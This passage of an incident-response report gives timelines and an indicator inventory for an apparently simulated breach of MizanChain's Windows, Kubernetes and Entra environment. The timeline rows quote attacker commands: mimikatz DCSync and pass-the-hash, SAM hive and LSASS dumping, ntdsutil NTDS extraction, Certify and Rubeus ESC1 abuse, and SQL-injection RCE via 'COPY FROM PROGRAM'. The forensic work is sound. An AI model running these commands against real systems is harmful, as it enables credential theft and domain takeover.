| T-033 | 12-06 19:47:05.208 / 19:50:51.360 | same | **DCSync (4662, Get-Changes only)** as `svc_settle` (MizanPay origin) — refused/partial | `security_4662_replication.jsonl` L2559254/L2557876 | dc01 | svc_settle | 10.10.1.20 | dc01 | [EVID-040] | Directly observed | High |
| T-034 | 12-06 19:48:38.352 | same | 4662 replication (Get-Changes) as `WEB01$` | `security_4662_replication.jsonl` L2558890 | dc01 | WEB01$ | 10.10.1.20 | dc01 | [EVID-040] | Directly observed | High |
| T-035 | 12-06 19:51:33 / 19:53:26 / 20:16:28 | same | Uploads `srv.ASHX`, `srv2.ASHX`, `f.ASHX` (sha256 `c9c51c0e…`) **accepted** | `logs-mizanpay.upload` | web01 | — | 37.27.52.19 | web01 | [EVID-012] | Directly observed | High |
| T-036 | 12-06 19:53–20:29 | same | Egress to C2 `artex.agenticir.si` from lnx01/k8s02/web01 (37 TCP flows, TLS) | `logs-mizan_egress.proxy` | lnx01/k8s02/web01 | — | 10.10.1.30/.20, 10.10.3.11 | 37.27.52.19 | [EVID-081] | Directly observed | High |
| T-037 | 12-06 20:00:46–48 | same | **[AZ]** C2 pulls **exactly six backup blobs** via SAS from `stmizanbackups/nightly/` | `StorageBlobLogs.jsonl` L159257-159262 | Storage | SAS | 37.27.52.19 | stmizanbackups | [EVID-261][EVID-264] | Directly observed | High |
| T-038 | 12-06 20:09–20:11 | same | **[RC]** `script95/98/99.ps1` stage `C:\CorpData\*`, etcd db, FY2025 zip, CRM csv → `C:\Temp\artex_stage` | `runcommand_decoded_payloads.txt` | fs01, web01 | SYSTEM | — | local | [EVID-055][EVID-084] | Directly observed | High |
| T-039 | 12-06 20:11:54 | same | **[RC]** `script0–2.ps1` loopback SMB enumeration `\\127.0.0.1\{IT,HR,Projects}` as `svc_settle` | `runcommand_playbook.txt` | fs01, web01 | SYSTEM | — | local | [EVID-051] | Directly observed | High |
| T-040 | 12-06 20:25:01–20:25:15 | same | `reg save hklm\{sam,security,system}`; `comsvcs.dll MiniDump` (lsass.dmp 181,334,899 B); `ntdsutil … ifm create full`; `net share artx=… /grant:Everyone,READ` | `ps_attacker_scripts.jsonl`; `sysmon_attacker_procs.jsonl` | dc01 | SYSTEM | — | local | [EVID-053][EVID-046] | Directly observed | High |
| T-041 | 12-06 20:25 | event.created in-window | **[MDE]** *Suspicious credential dump from NTDS.dit* + *Ntdsutil collecting AD information* + *Suspicious access to LSASS service* — detected, not blocked | `logs-microsoft_defender_endpoint.log` | dc01 | SYSTEM | — | local | [EVID-130] | Directly observed | High |
| T-042 | 12-06 20:28:05 | same | Scheduled task `\IT\Patch Saturday reminder` (user `r.cruz`) — **benign** | `security_4697_4698_services.jsonl` | ws01 | r.cruz | — | local | [EVID-061] | Directly observed | High |
| T-043 | 12-06 20:31:54–20:33:04 | same | `payments/deployer` SA re-reads all payments secrets (`curl/8.5.0`) | `logs-k8s.audit` | k8s | payments/deployer | 10.10.1.30 | k8s API | [EVID-033] | Directly observed | High |
| T-044 | 12-06 20:33:29 | same | **ADCS ESC1** 4886/4887 template `MizanVPNUser`, requester `svc_settle` → `CN=adm.r.cruz`, serial `…0009` | `security_adcs_4886_4887_4888.jsonl`; `ca01_cert_events.txt` | ca01 | svc_settle | 10.10.1.20 | ca01 | [EVID-041][EVID-045] | Directly observed | High |
| T-045 | 12-06 20:33:34 | same | `icacls C:\Temp\artx /grant Everyone:(OI)(CI)(RX)` | `sysmon_attacker_procs.jsonl` | dc01 | SYSTEM | — | local | [EVID-043] | Directly observed | High |
| T-046 | 12-06 20:34:04 | same | **Web shell `f.ASHX?p=\\10.10.1.10\artx\ifm\Active Directory\ntds.dit` → HTTP 200, 100,663,523 bytes (NTDS exfil)** | `logs-iis.access`; `iis_webshell.jsonl` | dc01 → web01 | — | 10.10.1.10 | 37.27.52.19 (via web shell) | [EVID-080][EVID-082] | Directly observed | High |
| T-047 | 12-06 20:35:59–20:37:16 | same | **[RC]** `mk.exe sekurlsa::pth /user:adm.r.cruz /ntlm:… /run:pth.bat`; marker on `\\dc01\C$`; `sc \\dc01 query` | `ps_attacker_scripts.jsonl` | web01 | SYSTEM | — | dc01 | [EVID-021] | Directly observed | High |
| T-048 | 12-06 20:53:08 / 20:53:12 | same | Upload `pp.exe` **rejected**; `pp.jpg` (same sha256 `441cb057…`) **accepted** (extension-filter bypass) | `logs-mizanpay.upload` | web01 | — | 37.27.52.19 | web01 | [EVID-012] | Directly observed | High |
| T-049 | 12-06 20:53:57–21:04:03 | same | `Certify.exe request --template MizanVPNUser --subject CN=adm.r.cruz`; `Rubeus asktgt …`; `mk.exe lsadump::dcsync /user:krbtgt` | `sysmon_attacker_procs.jsonl` | dc01 | SYSTEM | — | local | [EVID-043] | Directly observed | High |
| T-050 | 12-06 20:53:58 / 21:00:53 / 21:02:28 | same | ADCS ESC1 4886/4887 (serials `…000a`, `…000b`, and `CN=Renzon Cruz (admin)` SAN `adm.r.cruz@…`, `…000c`) | `security_adcs_4886_4887_4888.jsonl`; `ca01_cert_events.txt` | ca01 | svc_settle | 10.10.1.10 | ca01 | [EVID-041][EVID-045] | Directly observed | High |
| T-051 | 12-06 20:55:45 / 20:56:29 | same | 4662 **full** replication set (Get-Changes-All + In-Filtered-Set) as `dc01$` (on-host DCSync) | `security_4662_replication.jsonl` L2361770-2361792 | dc01 | dc01$ (SYSTEM) | 10.10.1.10 | dc01 | [EVID-040] | Directly observed | High |
| T-052 | 12-06 20:55–21:00 | same | **[AZ]** Graph-API recon from C2: `applications`/`servicePrincipals`/`directoryRoles`+members/`estimateAccess` (403→200) | `GraphAPIAuditEvents.jsonl` | Entra | adm.r.cruz/helpdesk.temp | 37.27.52.19 | Graph | [EVID-251] | Directly observed | High |
| T-053 | 12-06 20:57:09–21:00:59 | same | **[HOST]** Defender MPLog SDN queries for `C:\Temp\{Rubeus.exe,mk.exe,Certify.exe}`; `mk.exe` = `HackTool:Win32/Mimikatz!pz`; ASR `AUDIT` | `dc01_defender_mplog.txt` | dc01 | SYSTEM | — | local | [EVID-170] | Directly observed | High |
| T-054 | 12-06 20:59:36 | same | **[AZ]** `helpdesk.temp@mizanchain.com` sign-in **success** (`curl/7.88.1`) | `logs-azure.signinlogs` | Entra | helpdesk.temp | 37.27.52.19 | Entra | [EVID-073][EVID-253] | Directly observed | High |
| T-055 | 12-06 20:59:48 | same | **[AZ]** `helpdesk.temp` creates backdoor app **`pentest-i200-test`**; `addPass` 20:59:57; SP 20:59:58 | `directoryAudits.jsonl` L511-513 | Entra | helpdesk.temp | 37.27.52.19 | Entra | [EVID-070][EVID-250] | Directly observed | High |
| T-056 | 12-06 21:01:03 | same | **[RC]** ws01 `script74` `curl -o C:\artx\pp.jpg http://10.10.1.20/uploads/kyc/CUS-777777/pp.jpg` | `ps_attacker_scripts.jsonl` | ws01 | SYSTEM | — | web01 | [EVID-060] | Directly observed | High |
| T-057 | 12-06 21:02–21:18 | same | **[RC]** `script33–46.ps1` browser/DPAPI credential theft on ws01–ws07; loot renamed `i230_*`; uploaded via `put.ASHX` | `runcommand_decoded_payloads.txt` | ws01–ws07 | SYSTEM | — | web01 | [EVID-140] | Directly observed | High |
| T-058 | 12-06 21:03:01.867 | same | **PKINIT** TGT for `adm.r.cruz` (4768 PreAuthType 16) via ESC1 cert, from 10.10.1.10 | `security_kerberos_pkinit.jsonl` | dc01 | adm.r.cruz | 10.10.1.10 | dc01 | [EVID-042] | Directly observed | High |
| T-059 | 12-06 21:09:08–21:10:27 | same | **[HOST]** ca01 4688: `Rubeus ptt /ticket:adm.kirbi`; **`mk.exe "lsadump::dcsync … /user:krbtgt /authticket:…"`**; `Rubeus asktgs /ptt` | `ca01_host_process_events.txt` | ca01 | SYSTEM | — | dc01 | [EVID-200][EVID-044] | Directly observed | High |
| T-060 | 12-06 21:23–21:25 | same | SQLi `DELETE FROM artex_out` + `UNION SELECT string_agg(line…)` (OS command output retrieval) | `logs-azure.application_gateway`; `logs-mizanpay.api` | appgw/api | — | 37.27.52.19 | mizanpay-api | [EVID-011] | Directly observed | High |
| T-061 | 12-06 22:01–22:14 | same | **[RC]** ws02 `script58–69`: `Add-MpPreference` exclusions; `mk/mk2/mkx.exe sekurlsa::logonpasswords/cloudap/tickets`, `lsadump::cache` | `ps_attacker_scripts.jsonl` | ws02 | SYSTEM | — | local | [EVID-054] | Directly observed | High |
| T-062 | 12-06 23:00:19 | same | **[AZ]** `adm.r.cruz` (135.116.68.125) `Add member to role` | `logs-azure.auditlogs` | Entra | adm.r.cruz | 135.116.68.125 | Entra | [EVID-071] | Directly observed | High |
| T-063 | 12-06 23:01:36 | same | **[AZ]** `Add member to role outside of PIM (permanent)` → **`Helpdesk Temp` added to Global Administrator** | `directoryAudits.jsonl` L392/418 | Entra | adm.r.cruz | 135.116.68.125 | Entra | [EVID-071][EVID-252] | Directly observed | High |
| T-064 | 12-06 23:14:00–23:16 | same | `esentutl /y /vss …\config\SAM /d SAM\SAM.hiv` (via `wmiprvse`) | `ps_attacker_scripts.jsonl` | ws02 | SYSTEM | — | local | [EVID-054][EVID-142] | Directly observed | High |
| T-065 | 12-06 23:15:28 / 23:18:27 / 23:19:22 | same | `net use R: \\10.10.1.10\artx /user:svc_settle …`; `… /user:adm.r.cruz …`; `sc \\10.10.1.10 query NTDS` | `security_4648_explicit.jsonl`; `sysmon_attacker_procs.jsonl` | ws04 | svc_settle / adm.r.cruz | 10.10.2.13 | dc01 | [EVID-062] | Directly observed | High |
| T-066 | 12-06 23:22:02 / 23:24:43 | same | **[AZ]** `adm.r.cruz` updates `SIM-Vendor Cloud Backup Connector`; adds credential `pentest-i251` (`addPass` 403→200) | `directoryAudits.jsonl` L388-390/397 | Entra | adm.r.cruz | 135.116.68.125 | Entra | [EVID-072][EVID-250] | Directly observed | High |
| T-067 | 12-06 23:22:58 | same | **[AZ]** `Add member to role outside of PIM (permanent)` → **`Renzon Cruz (admin)` added to Global Administrator** | `directoryAudits.jsonl` L765 | Entra | adm.r.cruz | 135.116.68.125 | Entra | [EVID-071][EVID-252] | Directly observed | High |
| T-068 | 12-06 23:31–23:38 | same | SQLi `CREATE TABLE artex_out_252 … COPY … FROM PROGRAM 'sh /tmp/pl.sh'` (repeat PostgreSQL RCE) | `logs-azure.application_gateway`; `logs-mizanpay.api` | appgw/api | — | 37.27.52.19 | mizanpay-api | [EVID-011] | Directly observed | High |
| T-069 | 12-06 23:32:25–23:38:33 | same | `payments/deployer` SA creates/deletes probe pod **`pentest-hijack-check`** | `logs-k8s.audit` | k8s | payments/deployer | 10.10.1.30 | k8s API | [EVID-223] | Directly observed | High |
| T-070 | 12-06 23:34 / 23:36 / 23:38 | same | **[HOST]** three `PUT /v2/mizan/settlement-engine/manifests/1.4.0` pushes append `COPY app/settle.py # hijack layer (pentest)` | `lnx01_attacker_workspace.txt` | lnx01 → registry | postgres | 10.10.1.30 | 10.10.3.11:30500 | [EVID-220] | Directly observed | High |
| T-071 | 12-06 23:34–23:38 | same | **[HOST]** rogue image layer `hj/app/settle.py` built: `HIJACK-MARKER-v2` + base64 dump of `/keys/*`, env, SA token | `lnx01_c2_download_and_stragglers.txt` | lnx01 | postgres | 10.10.1.30 | local | [EVID-221] | Directly observed | High |
| T-072 | 12-06 23:43 | same | **[HOST]** fs01 `net.exe use \\10.10.1.15\{Finance,HR,IT,Projects}` with cleartext `svc_settle` (share sweep) | `fs01_sysmon_attacker_commands.txt` | fs01 | SYSTEM | — | fs01 | [EVID-213] | Directly observed | High |
| T-073 | 12-06 23:50–23:53 | same | **[HOST]** fs01 `certutil -MergePFX` + `curl --cert cl.pfx … /api/v1/namespaces/kyc/secrets` (k8s API pivot) | `fs01_sysmon_attacker_commands.txt` | fs01 | SYSTEM | — | k8s:6443 | [EVID-212] | Directly observed | High |
| T-074 | 12-06 23:54:47–00:00:12 | same | `k.haddad` reads `infra/backup-objstore`, `kyc/kyc-screening-providers`, `kube-system/k8s02.node-password.k3s` | `logs-k8s.audit` | k8s | k.haddad | — | k8s API | [EVID-033] | Directly observed | High |
| T-075 | 12-06 23:54:09 / 00:01:04 | same | `svc_deploy` explicit-credential logons (4648) | `security_4648_explicit.jsonl` | dc01 | svc_deploy | — | dc01 | [EVID-022] | Directly observed | High |
| T-076 | 12-06 23:55 | same | **[HOST]** fs01 loot staged `C:\Temp\i267\loot\{fy2025.zip,hr_oct.zip,DecemberClose,k8s runbooks}` | `fs01_sysmon_attacker_commands.txt`; `windows_attacker_paths.txt` | fs01 | SYSTEM | — | local | [EVID-213][EVID-161] | Directly observed | High |
| T-077 | 12-06 23:57:58 | same | **[HOST]** `cloudadmin` ROPC attempt (`grant_type=password … cloudadmin …`) → `ropc.json`; **all attempts fail `50126` (CONTRADICTED)** | `fs01_sysmon_attacker_commands.txt`; `azure_entra_signins.txt` | fs01 → Entra | SYSTEM | 135.116.68.125 | Entra | [EVID-211][EVID-213a] | Command observed / cred contradicted | High |
| T-078 | 12-06 23:59:14–23:59:17 | same | `base64 -w0 sec/<ns>__<secret>.txt` then `cat sec/*.b64` — collection of all dumped k8s secrets | `logs-auditd.log` L217474/L217546/L217582 | lnx01 | postgres | 10.10.1.30 | local | [EVID-083] | Directly observed | High |
| T-079 | 12-07 00:01:02 | same | **[RC]** web01 `script26` IMDS token request (ARM+KeyVault); LDAPS bind `svc_deploy:…` to dc01:636 | `ps_attacker_scripts.jsonl` | web01 | SYSTEM | — | dc01:636 | [EVID-023] | Directly observed | High |
| T-080 | 12-07 00:05:03 | same | Last `MizanPay-Deploy` SP sign-in | `logs-azure.signinlogs` | Azure | SP 782c556c | — | ARM | [EVID-050] | Directly observed | High |
| T-081 | 12-07 00:05 | — | Attack window closes (documented scope) | `Azure Logs/README.md` | — | — | — | — | [EVID-100] | Documented | High |
| T-082 | 12-07 01:17:18 | same | Last `RUNCOMMAND/ACTION` failure (`VMExtensionProvisioningTimeout`) | `logs-azure.activitylogs` | DC01 | SP 782c556c | 37.27.52.19 | DC01 | [EVID-050][EVID-240] | Directly observed | High |
| T-083 | 12-07 03:17–03:23 | same | `velociraptor-client.agenticir.si` (31.97.59.174) collection transfers (post-incident IR, benign) | `logs-mizan_egress.proxy` | ws02/ws03/ws06 | — | 31.97.59.174 | hosts | [EVID-081] | Directly observed | High |
| T-084 | 12-07 04:15 / 05:15 / 06:15 | same | **[HOST]** k8s02 `settlement-engine` pod re-executes poisoned `settle.py` hourly: `HIJACK-MARKER-v2` + keys + env + token | `k8s_egress_triage.txt` | k8s02 | settlement-engine | — | local | [EVID-222] | Directly observed | High |
| T-085 | 12-07 15:48 | — | Dataset ends | `manifest.json` | — | — | — | — | [EVID-100] | Documented | High |

> **Timeline notes.** (1) All rows are UTC; "original timestamp" is the source-record time (equal to the
> UTC time for these sources; MDE rows use `event.created`/`process.start`). (2) Rows T-001–T-007 are
> pre-window context (provisioning baseline and the first attacker RunCommand). (3) The only duplicated
> event across planes is the ESC1 issuance, which appears in ELK (`security_adcs_4886_4887_4888.jsonl`),
> ca01 host `.evtx` (`ca01_cert_events.txt`) and Defender XDR — reported once here with all sources.
> (4) Rows **T-086 onward** are the additional-phase events; they **interleave chronologically**
> with T-001–T-085 but are listed separately so the existing master-timeline IDs are not renumbered. Labels:
> **[NET]** network capture · **[MEM]** memory · **[DISK]** full-disk · **[CORR]** correlation. Per-plane
> timelines (NT-01…NT-38, MT-01…MT-38, DT-01…DT-111) are preserved in the respective directories. (5) Some
> rows are occurrence-timed, others (memory/disk) are collection-timed (2026-12-07) — the distinction is
> noted per row and in §12.

### 6.1 Additional-phase timeline (network / memory / disk / correlation)

| Event ID | Timestamp (UTC) | Event | Source | Host | Identity | Evidence | Assessment |
|---|---|---|---|---|---|---|---|
| T-086 | 12-06 18:48 | **[NET]** Wire capture begins (the first portal request, 18:46:01Z, is pre-capture) | PCAP | fleet | — | [EVID-301] | Directly observed |
| T-087 | 12-06 18:54–23:41 | **[NET]** SQLi `/Track.aspx?ref=` observed on the wire | web01 `http.log` | web01 | — | [EVID-300] | Directly observed |
| T-088 | 12-06 18:56:33 | **[NET]/[DISK]** First web-shell (`.ASHX`) upload on the wire; shells resident in `uploads/kyc/` | PCAP / web01 disk | web01 | — | [EVID-300][EVID-382] | Directly observed |
| T-089 | 12-06 19:13–23:38 | **[NET]** PostgreSQL `COPY … FROM PROGRAM` RCE flows | PCAP | lnx01 | postgres | [EVID-300] | Directly observed |
| T-090 | 12-06 19:24 | **[NET]** Credentialed LDAP enum `/tmp/ld.py` → dc01:636 | PCAP | lnx01→dc01 | svc_settle | [EVID-300] | Directly observed |
| T-091 | 12-06 19:44–20:29 | **[DISK]** Egress proxy: C2 `37.27.52.19` **allow-listed**; recon **denied 403** | egress01 `haproxy.log` | egress01 | — | [EVID-383] | Directly observed |
| T-092 | 12-06 20:28–20:30 | **[NET]/[MEM]** Tooling pulled (`/lib.tgz`, `mk.exe`, `Certify.exe`); direct C2 fetch `code=000` | PCAP / lnx01 mem | lnx01, web01 | — | [EVID-300][EVID-343] | Directly observed |
| T-093 | 12-06 20:33:57–20:34:04 | **[NET]/[DISK]** NTDS.dit (**100,663,296 B**) exfil over `f.ASHX` UNC read | PCAP / dc01 disk | dc01→web01 | — | [EVID-300][EVID-386] | Directly observed |
| T-094 | 12-06 20:39:17 | **[MEM]/[DISK]** Interactive RDP side-session ws01→fs01 as `adm.r.cruz` (lock 20:49:40Z) | fs01 mem + TS/Security evtx | fs01 | adm.r.cruz | [EVID-396] | Directly observed |
| T-095 | 12-06 20:56 | **[DISK]/[CORR]** **Local SYSTEM DCSync on dc01 succeeded** (`krbtgt` + `adm.r.cruz`); remote attempts failed RPC 1825 | dc01 disk `C:\Temp\rep.txt` | dc01 | SYSTEM | [EVID-388] | Directly observed |
| T-096 | 12-06 21:02 | **[DISK]** CA-side ESC1 certificate issued for `adm.r.cruz@corp…` | ca01 CA DB (`MizanChain-Root-CA.edb`) | ca01 | svc_settle | [EVID-384] | Corroborated |
| T-097 | 12-06 21:09–21:11 | **[DISK]** ca01 Rubeus pass-the-ticket (`adm.kirbi`) as SYSTEM | ca01 disk / PSTranscripts | ca01 | SYSTEM | [EVID-384] | Directly observed |
| T-098 | 12-06 21:20:51–00:00:49 | **[DISK]** fs01 **second independent RunCommand pivot** (SYSTEM, Status 65–202) | fs01 disk | fs01 | SYSTEM | [EVID-391] | Directly observed |
| T-099 | 12-06 21:23–23:02 | **[DISK]** Hybrid-identity Provisioning Agent (gMSA) service restarts (System `7036`) | fs01 disk | fs01 | `pGMSA_59e1fd0b$` | [EVID-393] | Directly observed |
| T-100 | 12-06 22:09–23:25 | **[MEM]** ws02 Defender engine log: mimikatz `sekurlsa`/`tickets` + `comsvcs.dll MiniDump` → `lsass.dmp` | ws02 memory | ws02 | SYSTEM | [EVID-352] | Directly observed |
| T-101 | 12-06 23:08–23:11 | **[DISK]** ca01 `net view \\10.10.1.15` learns the fs01 Treasury share | ca01 disk | ca01 | SYSTEM | [EVID-385] | Directly observed |
| T-102 | 12-06 23:24:43 | **[DISK]/[CORR]** New Entra app credential added via the controlled Provisioning Agent | fs01 disk | fs01 | `pGMSA_59e1fd0b$` | [EVID-393] | Directly observed |
| T-103 | 12-06 23:47–23:55:46 | **[DISK]** Treasury/Finance/HR/IT loot staged → **`loot.zip` 2,462,555 B uploaded** | fs01 disk | fs01 | SYSTEM | [EVID-392] | Directly observed |
| T-104 | 12-06 23:48 | **[NET]** Wire capture stops on 13 hosts (lnx01 00:41Z, k8s02 01:34Z) | PCAP | fleet | — | [EVID-301] | Directly observed |
| T-105 | 12-06 23:50–23:53 | **[DISK]** fs01 k8s admin kubeconfig theft + **failed** API pivot (`code=000`) | fs01 disk | fs01 | SYSTEM | [EVID-395] | Directly observed |
| T-106 | 12-07 12:25–13:05 | **[MEM]** Memory acquisition window; attacker backdoor listener `up.py:9911` still running (13:04:32Z) | memory | lnx01 | postgres | [EVID-346] | Directly observed |

---

## 7. Entity Inventory and Consolidated Indicators

Consolidated across `ELK Logs`, `Forensics Triage` and `Azure Logs`. Status legend: **A** =
attacker-controlled/used · **V** = victim/compromised · **B** = benign/legitimate · **S** =
suspicious/unresolved. **No credential values are recorded here** — only the fact of exposure.

### 7.1 Hosts

| Host | IP | OS / role | Status | Primary findings |
|---|---|---|---|---|
| `web01.corp.mizanchain.com` | 10.10.1.20 | Windows / IIS MizanPay KYC + AppGW backend | V (initial access) | F1, F2, F23, F27 |
| `dc01.corp.mizanchain.com` | 10.10.1.10 | Windows / AD DC | V (domain compromise) | F4, F5, F8, F18 |
| `ca01.corp.mizanchain.com` | 10.10.1.25 | Windows / AD CS CA | V (ESC1) | F4.3, F20 |
| `fs01.corp.mizanchain.com` | 10.10.1.15 | Windows / file server + shares | V | F5, F21 |
| `lnx01` | 10.10.1.30 | Linux / PostgreSQL + k8s deploy host | V (first domain cred) | F3, F22 |
| `k8s01` | 10.10.3.10 | Linux / k8s control plane | V | F3, F22 |
| `k8s02` | 10.10.3.11 | Linux / k8s node + NodePort registry 30500 | V | F3, F22 |
| `ws01` | 10.10.2.10 | Windows workstation | V (staging; `\IT\*` tasks benign) | F6 |
| `ws02` | 10.10.2.11 | Windows workstation | V (mimikatz/DPAPI) | F5, F14 |
| `ws03` | 10.10.2.12 | Windows workstation | V | F14 |
| `ws04` | 10.10.2.13 | Windows workstation | V (lateral to `artx`) | F6 |
| `ws05` | 10.10.2.14 | Windows workstation | V | F14 |
| `ws06` | 10.10.2.15 | Windows workstation | V | F14 |
| `ws07` | 10.10.2.16 | Windows workstation | V | F14 |
| `egress01` | 10.10.0.4 | Linux / egress proxy | served as pivot | F3, F8 |
| `appgw-mizan` (AGW) | backend 10.10.4.4/.5 | Azure Application Gateway + WAF | V (Detection mode) | F1, F23 |
| `registry.corp.mizanchain.com:30500` | = 10.10.3.11:30500 | internal container registry (k8s02 NodePort) | V (poisoned) | F22 |

### 7.2 External network indicators

| Indicator | Role | Status | Notes |
|---|---|---|---|
| `37.27.52.19` | C2 — `artex.agenticir.si` | A | WAF source, RunCommand caller, Entra/Graph source, C2 egress (F8, F23, F24, F25, F27) |
| `135.116.68.125` | attacker secondary IP | A | Entra sign-ins (`adm.r.cruz`), KV read, early RunCommand (F5, F25) |
| `5.30.164.213` | Azure deploy/provisioning IP (`cloudadmin`) | B | legitimate lab provisioning; KV writes, RunCommand by `cloudadmin` (F24, F26) |
| `31.97.59.174` | Velociraptor IR client (`velociraptor-client.agenticir.si`) | B | post-incident collection (F8) |
| `191.215.36.104` | `es.agentic-ir.com` (Elastic/IR sink) | B | `elastic-otel-collector.exe` telemetry (F27) |
| `20.240.246.0` | **Azure App Gateway egress identity** (not a second attacker host) | B | SQLi POSTs denied 403 (F27; C-18/D-04) |
| `57.150.59.97` | Azure Blob (`stmizanbackups`/`stpcap…`) | B | lab backups + pcap shipping — **not** exfil (NF-14, C-22) |
| `artex.tail8bbedf.ts.net` | attacker Tailscale FQDN | A | NF-12 (NODATA on the wire; Medium) |
| `168.63.129.16` | Azure platform / wire-server | B | `network_entities.md` |
| `artex.agenticir.si` | C2 DNS name | A | resolves to `37.27.52.19` |
| `k8s.corp.mizanchain.com:6443` | k8s API server (public name) | V | fs01 cert pivot (F21) |
| `es.agentic-ir.com` | Elastic/IR reporting domain | B | 49,719 DNS queries (F26) |
| `mizanchain.com`, `mizanchain.onmicrosoft.com` | primary tenant domains | V | tenant `074e3f93-…` |
| `corp.mizanchain.com` | AD domain | V | NetBIOS `MIZAN`/`CORP` |
| `agentic-ir.com`, `agenticir.si` | operator/IR domains | A/B | C2 (A) vs Elastic sink (B) |

### 7.3 Accounts — Active Directory / on-prem

| Account | Type | Status | Evidence / exposure |
|---|---|---|---|
| `svc_settle` | service account (from k8s `settlement-ad` secret) | A/compromised | F3, F4, F5, F6, F20, F21 (cleartext pwd in `net use`) |
| `adm.r.cruz` | privileged admin (`Renzon Cruz (admin)`) | V/A | PKINIT cert F4.3, Entra GA F7, F25; NTLM pass-the-hash F5 |
| `r.cruz` | user (`Renzon Cruz`) | V | incidental logons; benign `\IT\*` task author (F6) |
| `svc_deploy` | service/deploy account | A/compromised | F3, F8 |
| `helpdesk.temp` | contractor account (env-provisioned 12-04) | A/compromised | plaintext pwd in AD `Description` (F11#1); Entra foothold F25 |
| `cloudadmin@mizanchain.onmicrosoft.com` | cloud admin (IT) | V | ROPC attempts **failed** (F21 correction); legit RunCommand author F24 |
| `admin@mizanchain.onmicrosoft.com` | Emergency Admin | V (pre-existing GA) | roleAssignments `8a045aed` (F25) |
| `e.costa@mizanchain.com` | user (Elena Costa) | V | password-sprayed → **account locked** (F25) |
| `mzcadmin` | local admin (k8s host / CA provisioning) | S | ca01 provisioning; unresolved failed logon k8s02 |
| `krbtgt` | AD domain service | V (ntds.dit + local DCSync) | F4.2; DF-48 |
| `j.doe`, `n.tanaka`, `h.larsen`, `r.patel`, `a.berg`, `c.hybrid`, `d.okafor`, `k.mueller`, `l.mansour`, `l.novak`, `m.khan`, `o.haddad`, `p.silva`, `s.ahmed`, `k.haddad` | users | V (spray targets / mailboxes) | F25, F26 |

### 7.4 Identities, apps and service principals (Entra / Azure)

| Name | appId | object id | Type | Status | Notes |
|---|---|---|---|---|---|
| `MizanPay-Deploy` | `91327cda-a569-45cc-b2f2-1cf56d56ce05` | SP `782c556c-af34-415b-be50-660359cdeb8d` | App/SP (VM Contributor) | A | attacker-used RunCommand 1,646× (F5, F24) |
| `pentest-i200-test` | `89be0609-5f55-4950-8fd2-46cb9f2497e7` | app `059645f4-…`; SP `c0df03f5-…` | App/SP | A (created) | backdoor app w/ credential, created 20:59:48 (F25) |
| `SIM-Vendor Cloud Backup Connector (simulated)` | `a79f1031-ecdd-40a2-a2b6-ee49af3f20bd` | app `5e40f32a-…`; SP `6cb11008-…` | App/SP | V (backdoored) | credential added 23:22/23:24 (F25) |
| `SecOps SIEM Connector` | `cf3edb1d-…` | SP `48bb8c1e-…` | App/SP | B | Graph audit reads (19:04) |
| `MizanPay-Monitoring` | `e7d63421-…` | SP `c6f9d191-…` | App/SP | B | monitor |
| `corp.mizanchain.com` | `b2980caf-…` | app `6459be1f-…` | App/SP | B | AD Connect app |
| `diag-alllogs-to-law` / `diag-alllogs-to-eventhub` | `f17331cd-…` / `4329d483-…` | SP `ea77f105-…` / `f1192294-…` | ManagedIdentity | B | diagnostic settings |
| host managed identities | — | web01 `679f75ab-…`, lnx01 `e512679b-…`, fs01 `67f6022f-…`, dc01 `ea65c68f-…`, ca01 `e1491ee2-…`, egress01 `56b52b99-…`, k8s01/02, ws01–07 | ManagedIdentity | V | IMDS token theft (F5); KV read by web01 MI (F26) |

### 7.5 Azure / tenant infrastructure

| Item | Value |
|---|---|
| Tenant ID | `074e3f93-4944-43f3-9f8d-6847e6bd7e04` |
| Subscription | `8dd530e7-ea00-47a8-914d-97e55b939292` (production; `rg-prod-compute`) |
| Log Analytics workspaces | `law-mizan-soc` (+ earlier `law-agenticir-mizan-tenant`) |
| Key Vaults | `kv-mizanpay-app`, `kv-mzc-ops-8dd530` |
| Storage accounts | `stmizanbackups` (nightly/), `stmzcevidbe5d71`, `stmzcckptbe5d71`, `stmzcflowbe5d71`, `stmzcckpt8dd530`, `stmzctelemetry8dd530` |
| NSGs | `NSG-PROD-WORKSTATIONS`, `-SERVERS`, `-K8S`, `-APPGW`, `-EGRESS` |
| Conditional Access | `Mizan - adm.r.cruz MFA except from lab office IP` (enabled); `Mizan - Require MFA for admins and cloudadmin` (enabled) |

### 7.6 Kubernetes / container entities

| Entity | Namespace / cluster | Notes |
|---|---|---|
| `deployer` ServiceAccount token | `payments` | stolen from lnx01 → API pivot (F3) |
| `settlement-ad` secret | `payments` | yielded `svc_settle` domain credential (F3) |
| `mizanpay-db`, `mizanpay-api-keys`, + 6 more | `payments` | 9 payment secrets dumped (F3, F8) |
| `settlement-bank` secret | `payments` | `bank_sftp_ed25519`, `payment_signing.pem` targeted by poisoned image (F22) |
| `kyc` namespace secrets | cluster | enumerated from fs01 client-cert pivot (F21) |
| `mizan/settlement-engine:1.4.0` | registry `registry.corp.mizanchain.com:30500` | poisoned image (F22) |
| `pentest-hijack-check` pod | `payments` | attacker probe pod (F22) |
| `settlement-engine` CronJob | `payments` | re-executes `HIJACK-MARKER-v2` hourly (F22) |
| `kube-system/k8s02.node-password.k3s` Secret | `kube-system` | read by the attacker (F3; MF-09) |
| `admin.kubeconfig` (cluster admin) | cluster | stolen from fs01; API pivot **failed** `code=000` (DF-55, C-34) |
| `/tmp/i267/kc` (attacker kubeconfig) | lnx01 | cluster-wide secret/config dump (MF-08, DF-04) |
| `k3s.yaml` (via kubelet `/logs/` traversal) | k8s02 | second cluster-admin credential path (DF-14) |
| `AZUREADSSOACC$` | AD / Entra | Seamless SSO account probed, **not read** (DF-49, C-30) |
| `pGMSA_59e1fd0b$` (AAD Connect Provisioning Agent gMSA) | fs01 / Entra | pre-installed agent *controlled*; new app credential added (DF-53, C-33) |

### 7.7 Attacker tooling (name → hash, no secrets)

| Tool | SHA-256 | Evidence |
|---|---|---|
| `mk.exe` (mimikatz 2.2.0, 1,355,264 B) | `61c0810a23580cf492a6ba4f7654566108331e7a4134c968c2d6a05261b2d8a1` (sha1 `e3b6ea8c46fa831cec6f235a5cf48b38a4ae8d69`) | F5, F15, F23; DF-21 |
| `pp.jpg` / `pp.exe` (PrintSpoofer) | `441cb057…` | F5, F23 |
| `f.ASHX` | `c9c51c0e…` | F8, F23 |
| `findstr.exe` (LOLBIN, looted SP secret) | `867816f8a714a87f5f573ebbe3a526931fbe787cc03b4ec7ac8a970c9d8c0264` | F5 |
